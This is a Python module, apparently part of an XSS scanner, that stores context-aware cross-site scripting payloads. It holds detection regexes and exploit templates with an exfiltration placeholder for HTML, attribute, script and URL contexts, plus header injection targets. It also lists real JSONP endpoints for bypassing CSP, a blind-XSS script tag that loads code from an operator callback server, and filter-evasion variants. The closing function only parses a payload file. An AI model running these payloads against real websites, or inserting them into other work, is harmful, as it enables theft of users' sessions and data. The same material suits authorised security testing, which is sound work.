"""
Context-aware XSS payloads.
Each entry: (probe, context_regex, exploit_payload_template)
The probe is sent first; if the probe string is reflected and the
surrounding context matches, the exploit payload is generated.
`{{PROBE}}` is replaced with a unique token per request.
"""
import logging
import os
import re

log = logging.getLogger(__name__)

PROBE = "xSs{rand}"

# Contexts detected by inspecting the reflected response around the probe.
CONTEXTS = {
    "html":       r"<[a-zA-Z][^>]*>\s*{probe}",          # between tags
    "attr_dq":    r'="[^"]*{probe}',                     # inside "..." attribute
    "attr_sq":    r"='[^']*{probe}",                     # inside '...' attribute
    "js_string":  r'["\'][^"\']*{probe}',                # inside a JS string literal
    "js_block":   r"<script[^>]*>[^<]*{probe}",          # inside <script> body
    "href":       r'href="[^"]*{probe}',                 # inside href
    "src":        r'src="[^"]*{probe}',                  # inside src
}

# Exploit payloads per context. `{{EXFIL}}` is replaced by the loader.
EXPLOIT = {
    "html":      '<img src=x onerror="{{EXFIL}}">',
    "attr_dq":   '"><img src=x onerror="{{EXFIL}}">',
    "attr_sq":   "'><img src=x onerror=\"{{EXFIL}}\">",
    "js_string": '";{{EXFIL}};//',
    "js_string_sq": "';{{EXFIL}};//",
    "js_block":  '</script><script>{{EXFIL}}</script>',
    "href":      'javascript:{{EXFIL}}',
    "src":       'x" onerror="{{EXFIL}}',
}

# Header injection probes
HEADERS = ["Referer", "X-Forwarded-Host", "User-Agent", "Origin", "Cookie"]

# Known JSONP endpoints used as CSP bypass callbacks.
# Each template contains a {cb} placeholder for the callback name.
# NOTE: a JSONP bypass only helps if the target's CSP allowlists the
# endpoint's host in script-src (or the page has no CSP at all).
JSONP_ENDPOINTS = [
    "https://en.wikipedia.org/w/api.php?action=query&format=json&callback={cb}",
    "https://www.flickr.com/services/feeds/photos_public.gne?format=json&jsoncallback={cb}",
    "https://www.reddit.com/.json?jsonp={cb}",
]

# Blind XSS: fires a request to the operator's collaborator/callback
# server when the payload executes out of band. {cb} is the callback
# base URL (BLIND_CALLBACK_URL), {token} is a unique per-probe token.
BLIND_TEMPLATE = '<script src="{cb}/{token}"></script>'

# Order in which evasion variants are attempted after the raw payload.
# "raw" is always tried first by the scanner; these follow.
EVASION_ORDER = [
    "html_entity_dec", "html_entity_hex", "case_mutation",
    "unicode_esc", "comment_pad", "mixed_ent_case",
    "mixed_ent_uni", "null_pad",
]

# Trailing "# ctx: <context>" / "# name: <label>" tags on a community
# payload line. Only a tag at the very end of the line counts, so a
# payload that happens to contain " # " elsewhere is left intact.
_TAG_RE = re.compile(r"\s+#\s*(ctx|name)\s*:\s*([A-Za-z0-9_.\-]+)\s*$")


def load_community_payloads(path):
    """Load community payloads from a file.

    Returns a list of dicts {payload, ctx, name}. One payload per line;
    lines starting with # are comments and blank lines are ignored.
    A payload may carry trailing tags: `# ctx: <context>` (the context
    it is written for — html, attr_dq, attr_sq, js_string, js_block,
    href, src; untagged payloads are tried for every context) and
    `# name: <label>` (a label for the report; without one the payload's
    index in the list is used). A payload may contain a {TOKEN}
    placeholder, replaced per-request with a unique token; the
    reflection check then looks for that token.
    Relative paths resolve against this file's directory. A missing
    file is not an error: it logs a note and returns [].
    """
    if not os.path.isabs(path):
        path = os.path.join(os.path.dirname(os.path.abspath(__file__)), path)
    try:
        with open(path, encoding="utf-8") as fh:
            text = fh.read()
    except FileNotFoundError:
        log.info("community payload file not found, skipping: %s", path)
        return []
    except OSError as e:
        log.warning("could not read community payloads %s: %s", path, e)
        return []
    out = []
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        tags = {}
        while True:
            m = _TAG_RE.search(line)
            if not m:
                break
            tags[m.group(1)] = m.group(2)
            line = line[:m.start()].rstrip()
        if line:
            out.append({"payload": line, "ctx": tags.get("ctx"),
                        "name": tags.get("name")})
    return out